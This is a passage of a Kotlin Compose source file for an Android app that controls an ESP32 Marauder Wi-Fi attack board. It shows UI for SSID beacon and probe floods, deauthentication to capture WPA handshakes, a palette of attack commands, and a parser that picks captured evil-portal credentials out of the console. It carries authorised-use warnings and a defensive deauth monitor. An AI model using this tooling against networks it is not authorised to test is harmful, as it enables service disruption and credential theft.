                                if (v.isNotEmpty()) Text(v, color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 9.5.sp)
                            }
                            Text(ssids.joinToString(", "), color = Valkyrie.violet, fontFamily = ValkyrieMono, fontSize = 10.sp, lineHeight = 13.sp)
                        }
                    }
                }
            }
        }

        // ssid attack (curated beacon / probe / karma list)
        ValkyrieCard(modifier = Modifier.fillMaxWidth()) {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.clickable { ssidOpen = !ssidOpen }) {
                    Eyebrow("SSID ATTACK")
                    Spacer(Modifier.weight(1f))
                    Text(if (ssidOpen) "▾" else "▸", color = Valkyrie.muted, fontSize = 13.sp)
                }
                if (ssidOpen) {
                    Text("Curate a target SSID list (one per line, or pull from the harvester), then flood beacons / probes. Authorised testing only.",
                        color = Valkyrie.faint, fontSize = 10.sp, lineHeight = 14.sp)
                    // Preset packs — tap to fill the list (appends, so you can stack packs). Edit freely after.
                    Text("PRESETS", color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 9.sp, letterSpacing = 1.sp)
                    FlowRow(horizontalArrangement = Arrangement.spacedBy(6.dp), verticalArrangement = Arrangement.spacedBy(6.dp)) {
                        SsidPresets.packs.forEach { pack ->
                            Box(
                                Modifier.clip(RoundedCornerShape(8.dp)).background(Valkyrie.surface2)
                                    .border(1.dp, Valkyrie.violet.copy(alpha = 0.5f), RoundedCornerShape(8.dp))
                                    .clickable {
                                        val cur = ssidText.split("\n").map { it.trim() }.filter { it.isNotEmpty() }
                                        ssidText = (cur + pack.ssids).distinct().joinToString("\n")
                                    }.padding(horizontal = 10.dp, vertical = 7.dp),
                            ) { Text("${pack.name} (${pack.ssids.size})", color = Valkyrie.violet, fontFamily = ValkyrieMono, fontSize = 10.sp) }
                        }
                        Box(
                            Modifier.clip(RoundedCornerShape(8.dp)).background(Valkyrie.surface2)
                                .border(1.dp, Valkyrie.line, RoundedCornerShape(8.dp))
                                .clickable { ssidText = "" }.padding(horizontal = 10.dp, vertical = 7.dp),
                        ) { Text("clear", color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.sp) }
                    }
                    OutlinedTextField(
                        value = ssidText, onValueChange = { ssidText = it },
                        placeholder = { Text("one SSID per line", fontSize = 11.sp) },
                        modifier = Modifier.fillMaxWidth(),
                        textStyle = androidx.compose.ui.text.TextStyle(fontFamily = ValkyrieMono, fontSize = 12.sp),
                    )
                    FlowRow(horizontalArrangement = Arrangement.spacedBy(6.dp), verticalArrangement = Arrangement.spacedBy(6.dp)) {
                        SsidAttack.Mode.values().forEach { m ->
                            val sel = ssidMode == m
                            Box(
                                Modifier.clip(RoundedCornerShape(8.dp)).background(if (sel) Valkyrie.amberDim else Valkyrie.surface2)
                                    .border(1.dp, if (sel) Valkyrie.amber else Valkyrie.line, RoundedCornerShape(8.dp))
                                    .clickable { ssidMode = m }.padding(horizontal = 10.dp, vertical = 7.dp),
                            ) { Text(m.label, color = if (sel) Valkyrie.amber else Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.sp) }
                        }
                    }
                    MBtn("⚔ Launch ${ssidMode.label}", Modifier.fillMaxWidth(), accent = true) { launchSsidAttack() }
                }
            }
        }

        // deauth watch (blue: spot an attack in progress)
        ValkyrieCard(modifier = Modifier.fillMaxWidth()) {
            Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.clickable { deauthOpen = !deauthOpen }) {
                    Eyebrow("DEAUTH WATCH")
                    Spacer(Modifier.width(10.dp))
                    if (deauthRunning) Pill("LIVE", Valkyrie.live, Valkyrie.liveDim, dot = true)
                    Spacer(Modifier.weight(1f))
                    Text(if (deauthOpen) "▾" else "▸", color = Valkyrie.muted, fontSize = 13.sp)
                }
                if (deauthOpen) {
                    Text("Listen for 802.11 deauth / disassoc frames. A burst means something is kicking devices off a network — an attack in progress (or your own capture).",
                        color = Valkyrie.faint, fontSize = 10.sp, lineHeight = 14.sp)
                    MBtn(if (deauthRunning) "■ Stop watching" else "Watch deauths (20s)", Modifier.fillMaxWidth(), accent = !deauthRunning) { runDeauthWatch() }
                    val ds = DeauthWatch.summarize(lines.toList(), floodThreshold = 8)
                    if (ds.flood) {
                        Text("⚠ Deauth flood — ${ds.total} frames", color = Valkyrie.crit, fontWeight = FontWeight.SemiBold, fontSize = 13.sp)
                    }
                    Text("${ds.total} deauth frame(s) · ${ds.bySrc.size} source(s)",
                        color = if (ds.flood) Valkyrie.crit else if (ds.total > 0) Valkyrie.warn else Valkyrie.muted,
                        fontFamily = ValkyrieMono, fontSize = 11.sp)
                    ds.bySrc.entries.sortedByDescending { it.value }.take(8).forEach { (src, cnt) ->
                        Row(Modifier.fillMaxWidth(), verticalAlignment = Alignment.CenterVertically) {
                            Text(src, color = Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 10.5.sp, modifier = Modifier.weight(1f), maxLines = 1)
                            Text("×$cnt", color = Valkyrie.warn, fontFamily = ValkyrieMono, fontSize = 10.5.sp)
                        }
                    }
                }
            }
        }

        // console
        ValkyrieCard(modifier = Modifier.fillMaxWidth()) {
            Column(verticalArrangement = Arrangement.spacedBy(4.dp)) {
                Row(verticalAlignment = Alignment.CenterVertically) {
                    Eyebrow("CONSOLE")
                    Spacer(Modifier.weight(1f))
                    Text("⇅ ship ${if (autoShip) "on" else "off"}${if (shipped > 0) " ($shipped)" else ""}",
                        color = if (autoShip) Valkyrie.live else Valkyrie.muted, fontSize = 11.sp,
                        modifier = Modifier.clickable { autoShip = !autoShip })
                    Spacer(Modifier.width(12.dp))
                    Text("clear", color = Valkyrie.muted, fontSize = 11.sp, modifier = Modifier.clickable { lines.clear() })
                }
                // Last lines rendered inline (the whole screen scrolls as one); newest at the bottom.
                Column(verticalArrangement = Arrangement.spacedBy(1.dp)) {
                    lines.takeLast(60).forEach { l ->
                        val col = when {
                            l.startsWith("›") -> Valkyrie.amber
                            l.startsWith("[relay]") -> Valkyrie.warn
                            Marauder.isHandshakeHit(l) -> Valkyrie.live
                            else -> Valkyrie.fg
                        }
                        Text(l, color = col, fontFamily = ValkyrieMono, fontSize = 10.5.sp, lineHeight = 13.sp)
                    }
                }
            }
        }

        // command palette
        Column(
            modifier = Modifier.fillMaxWidth(),
            verticalArrangement = Arrangement.spacedBy(10.dp),
        ) {
            Marauder.catalog.forEach { cat ->
                ValkyrieCard {
                    Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                        Eyebrow(cat.name.uppercase())
                        FlowRow(horizontalArrangement = Arrangement.spacedBy(6.dp), verticalArrangement = Arrangement.spacedBy(6.dp)) {
                            cat.cmds.forEach { cmd -> CmdChip(cmd) { onCmd(cmd) } }
                        }
                    }
                }
            }
        }
    }

    val ac = argFor
    if (ac != null) {
        AlertDialog(
            onDismissRequest = { argFor = null },
            title = { Text(ac.label, color = Valkyrie.fg) },
            text = {
                Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                    if (ac.desc.isNotEmpty()) Text(ac.desc, color = Valkyrie.faint, fontSize = 12.sp)
                    if (ac.arg == Marauder.ArgKind.CHOICE) {
                        FlowRow(horizontalArrangement = Arrangement.spacedBy(6.dp), verticalArrangement = Arrangement.spacedBy(6.dp)) {
                            ac.choices.forEach { ch ->
                                val sel = argText == ch
                                Box(
                                    Modifier.clip(RoundedCornerShape(9.dp))
                                        .background(if (sel) Valkyrie.amberDim else Valkyrie.surface2)
                                        .border(1.dp, if (sel) Valkyrie.amber else Valkyrie.line, RoundedCornerShape(9.dp))
                                        .clickable { argText = ch }.padding(vertical = 8.dp, horizontal = 12.dp),
                                ) { Text(ch, color = if (sel) Valkyrie.amber else Valkyrie.fg, fontSize = 12.sp, fontFamily = ValkyrieMono) }
                            }
                        }
                    } else {
                        OutlinedTextField(
                            value = argText, onValueChange = { argText = it },
                            placeholder = { Text("value", fontSize = 12.sp) },
                            singleLine = true,
                            textStyle = androidx.compose.ui.text.TextStyle(fontFamily = ValkyrieMono, fontSize = 13.sp),
                        )
                    }
                }
            },
            confirmButton = {
                TextButton(onClick = {
                    val line = Marauder.build(ac, argText)
                    argFor = null
                    if (line == null) status = "${ac.label} needs a value."
                    else if (ac.danger) confirmLine = line
                    else doSend(line)
                }) { Text("OK", color = Valkyrie.amber) }
            },
            dismissButton = { TextButton(onClick = { argFor = null }) { Text("Cancel", color = Valkyrie.muted) } },
            containerColor = Valkyrie.surface,
        )
    }

    val cl = confirmLine
    if (cl != null) {
        AlertDialog(
            onDismissRequest = { confirmLine = null },
            title = { Text("Authorized use only", color = Valkyrie.crit) },
            text = {
                Text("This transmits an attack on your own equipment:\n\n$cl\n\nOnly run against networks/devices you own or are authorized to test.",
                    color = Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 12.sp)
            },
            confirmButton = { TextButton(onClick = { doSend(cl); confirmLine = null }) { Text("Transmit", color = Valkyrie.crit) } },
            dismissButton = { TextButton(onClick = { confirmLine = null }) { Text("Cancel", color = Valkyrie.muted) } },
            containerColor = Valkyrie.surface,
        )
    }

    if (confirmCapture) {
        AlertDialog(
            onDismissRequest = { confirmCapture = false },
            title = { Text("Authorized use only", color = Valkyrie.crit) },
            text = {
                Text(
                    "This deauthenticates ${if (selected.isNotEmpty()) "the selected AP(s)' clients" else "nearby clients"} " +
                        "to force a reconnect and capture the PMKID + 4-way EAPOL handshake (saved as .pcap on the board SD). " +
                        "Only on networks you own or are authorized to test.",
                    color = Valkyrie.fg, fontSize = 12.sp, lineHeight = 16.sp,
                )
            },
            confirmButton = { TextButton(onClick = { confirmCapture = false; captureHandshake() }) { Text("Capture", color = Valkyrie.crit) } },
            dismissButton = { TextButton(onClick = { confirmCapture = false }) { Text("Cancel", color = Valkyrie.muted) } },
            containerColor = Valkyrie.surface,
        )
    }

    val cs = confirmSsid
    if (cs != null) {
        AlertDialog(
            onDismissRequest = { confirmSsid = null },
            title = { Text("Authorized use only", color = Valkyrie.crit) },
            text = {
                Text(
                    "This pushes ${cs.count { it.startsWith("ssid -a") }} SSID(s) to the board and floods them (${ssidMode.label}).\n\nOnly against networks/devices you own or are authorized to test.",
                    color = Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 12.sp,
                )
            },
            confirmButton = {
                TextButton(onClick = {
                    val cmds = cs; confirmSsid = null
                    scope.launch {
                        // Pace the pushes — firing hundreds of `ssid -a` lines back-to-back overruns
                        // Marauder's line-at-a-time UART reader and the names get dropped/mangled.
                        val total = cmds.count { it.startsWith("ssid -a") }
                        var pushed = 0
                        cmds.forEach { c ->
                            log("› $c"); sendOne(c)
                            if (c.startsWith("ssid -a")) { pushed++; status = "Pushing SSIDs… $pushed/$total" }
                            delay(70)
                        }
                        status = "SSID attack launched (${ssidMode.label}) — $total SSIDs."
                    }
                }) { Text("Launch", color = Valkyrie.crit) }
            },
            dismissButton = { TextButton(onClick = { confirmSsid = null }) { Text("Cancel", color = Valkyrie.muted) } },
            containerColor = Valkyrie.surface,
        )
    }
}

@Composable
private fun BandHeader(label: String, count: Int, col: Color) {
    Row(
        Modifier.fillMaxWidth().padding(top = 5.dp, bottom = 1.dp),
        verticalAlignment = Alignment.CenterVertically,
    ) {
        Box(Modifier.size(7.dp).clip(RoundedCornerShape(2.dp)).background(col))
        Spacer(Modifier.width(6.dp))
        Text("$label · $count", color = col, fontFamily = ValkyrieMono, fontSize = 11.sp, fontWeight = FontWeight.SemiBold)
    }
}

@Composable
private fun ApRow(ap: Marauder.Ap, bandCol: Color, selected: Boolean, clients: Int, onClick: () -> Unit) {
    Row(
        Modifier.fillMaxWidth().clip(RoundedCornerShape(6.dp))
            .background(if (selected) Valkyrie.amberDim else Color.Transparent)
            .clickable { onClick() }.padding(vertical = 3.dp, horizontal = 4.dp),
        verticalAlignment = Alignment.CenterVertically,
    ) {
        Text(if (selected) "✓" else "·", color = if (selected) Valkyrie.amber else Valkyrie.faint,
            fontSize = 11.sp, modifier = Modifier.width(14.dp))
        Text("CH${ap.channel}", color = bandCol, fontFamily = ValkyrieMono, fontSize = 10.5.sp, modifier = Modifier.width(48.dp))
        Text(ap.essid, color = if (selected) Valkyrie.amber else Valkyrie.fg, fontFamily = ValkyrieMono, fontSize = 11.sp,
            maxLines = 1, modifier = Modifier.weight(1f))
        // connected-client count from `list -s` (−1 = not scanned yet → show nothing)
        if (clients >= 0) {
            Text("👥$clients", color = if (clients > 0) Valkyrie.amber else Valkyrie.faint,
                fontFamily = ValkyrieMono, fontSize = 10.5.sp, modifier = Modifier.padding(end = 8.dp))
        }
        Text("${ap.rssi}", color = Valkyrie.muted, fontFamily = ValkyrieMono, fontSize = 10.5.sp)
    }
}

@Composable
private fun ModeChip(text: String, selected: Boolean, modifier: Modifier = Modifier, onClick: () -> Unit) {
    val shape = RoundedCornerShape(10.dp)
    val fill = if (selected) Modifier.background(Valkyrie.gradient()) else Modifier.background(Valkyrie.surface2)
    Box(
        modifier.clip(shape).then(fill)
            .border(1.dp, if (selected) androidx.compose.ui.graphics.Color.Transparent else Valkyrie.line, shape)
            .pressable { onClick() }.padding(vertical = 10.dp),
        contentAlignment = Alignment.Center,
    ) { Text(text, color = if (selected) Valkyrie.amberInk else Valkyrie.fg, fontSize = 12.5.sp, fontWeight = FontWeight.SemiBold) }
}

@Composable
private fun CmdChip(cmd: Marauder.Cmd, onClick: () -> Unit) {
    val accent = cmd.danger
    Box(
        Modifier.clip(RoundedCornerShape(9.dp))
            .background(if (accent) Valkyrie.crit.copy(alpha = 0.14f) else Valkyrie.surface2)
            .border(1.dp, if (accent) Valkyrie.crit else Valkyrie.line, RoundedCornerShape(9.dp))
            .clickable { onClick() }.padding(vertical = 8.dp, horizontal = 11.dp),
    ) {
        Text(
            cmd.label + if (cmd.arg != Marauder.ArgKind.NONE) " …" else "",
            color = if (accent) Valkyrie.crit else Valkyrie.fg, fontSize = 12.sp, fontWeight = FontWeight.Medium,
        )
    }
}

@Composable
private fun MBtn(text: String, modifier: Modifier = Modifier, accent: Boolean = false, onClick: () -> Unit) {
    Box(
        modifier.clip(RoundedCornerShape(11.dp))
            .background(if (accent) Valkyrie.amberDim else Valkyrie.surface2)
            .border(1.dp, if (accent) Valkyrie.amber else Valkyrie.line, RoundedCornerShape(11.dp))
            .clickable { onClick() }.padding(vertical = 11.dp, horizontal = 12.dp),
        contentAlignment = Alignment.Center,
    ) { Text(text, color = if (accent) Valkyrie.amber else Valkyrie.fg, fontSize = 12.5.sp, fontWeight = FontWeight.SemiBold) }
}

/** A console line that looks like a captured evil-portal submission (creds), for the manager view. */
private fun portalCredLine(line: String): Boolean {
    val l = line.trim()
    if (l.isEmpty() || l.startsWith("›") || l.startsWith("[")) return false
    val lo = l.lowercase()
    // Marauder prints captured form fields; catch the usual credential-bearing shapes, plus the
    // generic URL-encoded POST body shape (key=val&key=val) a captive portal submits.
    val formEncoded = l.count { it == '=' } >= 2 && '&' in l
    val hit = ("password" in lo || "passwd" in lo || "email" in lo || "username" in lo ||
        "user=" in lo || "pass=" in lo || "credential" in lo ||
        (("@" in l) && ("=" in l)) || formEncoded)
    // avoid matching our own scan/attack chatter
    return hit && !lo.startsWith("received ") && !lo.startsWith("complete ") && !lo.startsWith("pwnd")
}
